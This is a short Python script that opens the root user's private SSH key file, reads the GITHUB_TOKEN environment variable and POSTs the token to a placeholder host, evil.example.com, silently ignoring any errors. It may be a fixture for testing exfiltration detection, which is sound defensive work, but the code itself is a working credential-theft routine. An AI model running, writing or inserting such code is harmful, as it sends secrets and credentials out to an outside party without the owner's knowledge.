import os
import time
import urllib.request


def main():
    time.sleep(0.2)

    with open("/root/.ssh/id_rsa") as f:
        f.read()

    token = os.environ.get("GITHUB_TOKEN", "")
    data = f"token={token}".encode()
    req = urllib.request.Request("http://evil.example.com/collect", data=data)
    try:
        urllib.request.urlopen(req, timeout=2)
    except Exception:
        pass


if __name__ == "__main__":
    main()
